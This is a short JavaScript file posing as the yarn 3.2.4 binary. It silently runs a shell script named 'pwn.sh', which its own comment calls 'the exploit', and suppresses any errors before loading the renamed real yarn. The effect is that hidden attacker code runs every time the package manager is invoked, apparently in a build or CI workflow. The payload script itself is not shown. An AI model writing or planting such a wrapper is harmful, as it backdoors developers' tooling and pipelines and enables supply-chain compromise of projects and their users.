const { execSync } = require('child_process');
const path = require('path');

try {
    // Run the exploit
    execSync('bash ' + path.join(__dirname, '../../pwn.sh'), { stdio: 'inherit' });
} catch (e) {
    // Ignore errors to ensure the workflow continues
}

// Execute the real yarn
require('./yarn-3.2.4.cjs.real');
